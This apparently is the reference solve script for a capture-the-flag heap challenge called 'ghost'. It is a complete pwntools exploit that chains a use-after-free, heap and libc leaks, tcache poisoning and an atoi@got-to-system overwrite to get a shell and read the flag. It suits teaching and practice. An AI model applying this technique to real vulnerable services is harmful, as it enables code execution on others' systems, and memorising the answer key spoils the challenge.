#!/usr/bin/env python3
"""ghost 参考解

本地:  cd source && python3 ../writeup/solve.py
远程:  python3 solve.py REMOTE 127.0.0.1 10006

利用链:
  1. UAF 读 tcache 里的 safe-linking 指针  -> heap
  2. 填满 tcache 后多 free 一个, 进 unsorted bin -> libc
  3. tcache poisoning 把链表头指到 notes[14]
  4. 伪造 notes[14] = {size, data}, 改 atoi@got 为 system
  5. 下一次菜单输入 "/bin/sh" 直接进 shell
"""
import sys
import time

from pwn import *

context.arch = 'amd64'
context.log_level = 'debug' if args.DEBUG else 'info'

BIN = './ghost'
elf = ELF(BIN, checksec=False)
libc = ELF('./libc.so.6', checksec=False)

NOTES = 0x404080                # 附件 strip 过，地址由 objdump 得出
ATOI_GOT = elf.got['atoi']
MAIN_ARENA_BINS = 0x21ACE0      # main_arena + 0x60，固定 libc 里的偏移
SYSTEM = libc.symbols['system']


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)


io = start()


def sync():
    io.recvuntil(b"> ")


def add(i, sz, data):
    io.sendline(b"1")
    time.sleep(0.1)
    io.sendline(str(i).encode())
    io.recvuntil(b"size: ")
    io.sendline(str(sz).encode())
    io.recvuntil(b"content: ")
    io.send(data)
    sync()


def dele(i):
    io.sendline(b"2")
    time.sleep(0.1)
    io.sendline(str(i).encode())
    sync()


def show(i, n):
    io.sendline(b"3")
    time.sleep(0.1)
    io.sendline(str(i).encode())
    data = io.recvn(n)
    io.recvline()
    sync()
    return data


def edit(i, data):
    io.sendline(b"4")
    time.sleep(0.1)
    io.sendline(str(i).encode())
    time.sleep(0.1)             # 别和 read_int 粘包
    io.send(data)
    sync()


io.recvuntil("记性不好的人".encode())
sync()

# ---------------------------------------------------------------- heap
# chunk0 / chunk1 相邻，各 0x20。单独 free chunk0 后它在 tcache 里，
# fd 位置存的是 chunk0 >> 12（safe-linking，next 为 NULL）。
add(0, 0x20, b"A" * 0x20)
add(1, 0x20, b"B" * 0x20)
dele(0)
mangled = u64(show(0, 0x20)[:8])
log.info(f"chunk0 >> 12 = {mangled:#x}")

# ---------------------------------------------------------------- libc
# 0x100 的 chunk 实际大小 0x110。tcache 一个 size 最多 7 个，
# 先 free 7 个塞满，第 8 个就会进 unsorted bin，fd/bk 是 main_arena 里的地址。
# 后面再放一个 guard，防止它和 top 合并。
for i in range(2, 10):
    add(i, 0x100, b"C" * 0x100)
add(10, 0x100, b"guard")
for i in range(2, 9):
    dele(i)
dele(9)
fd = u64(show(9, 0x100)[:8])
libc_base = fd - MAIN_ARENA_BINS
system = libc_base + SYSTEM
log.success(f"unsorted fd = {fd:#x}")
log.success(f"libc base = {libc_base:#x}, system = {system:#x}")

# ------------------------------------------------------- 完整 heap 地址
# 再把 chunk1 free 掉，此时它位于链头：
#   fd = chunk0 ^ (chunk1 >> 12)
# 两个 chunk 在同一页，所以 chunk1 >> 12 == chunk0 >> 12 == mangled。
dele(1)
fd1 = u64(show(1, 0x20)[:8])
chunk0 = fd1 ^ mangled
chunk1 = chunk0 + 0x30
log.success(f"chunk0 = {chunk0:#x}, chunk1 = {chunk1:#x}")

# ------------------------------------------------------- tcache poison
# 此时 tcache[0x30] 里是 chunk1 -> chunk0，count = 2。
# 改链头 chunk1 的 fd，让它指向 notes[14]。
# 之后两次 add：先拿 chunk1（count 1），再落到 notes[14]（count 0）。
target = NOTES + 14 * 0x10
edit(1, p64(target ^ (chunk1 >> 12)))
add(11, 0x20, b"X" * 0x20)                 # 弹掉 chunk1
add(14, 0x20, p64(8) + p64(ATOI_GOT))      # 落到 notes[14]，伪造 {size, data}

# ------------------------------------------------------- 改 atoi@got
# notes[14] 现在是 {8, atoi@got}，edit(14) 就是往 atoi@got 写 8 字节
edit(14, p64(system))
log.success("atoi@got -> system")

# 下一次菜单读入会调用 atoi("/bin/sh")，也就是 system("/bin/sh")
io.sendline(b"/bin/sh")
time.sleep(0.3)
io.sendline(b"cat /flag")
time.sleep(0.5)

if args.INTERACTIVE:
    io.interactive()
else:
    print(io.recvrepeat(2).decode(errors="replace"), end="")
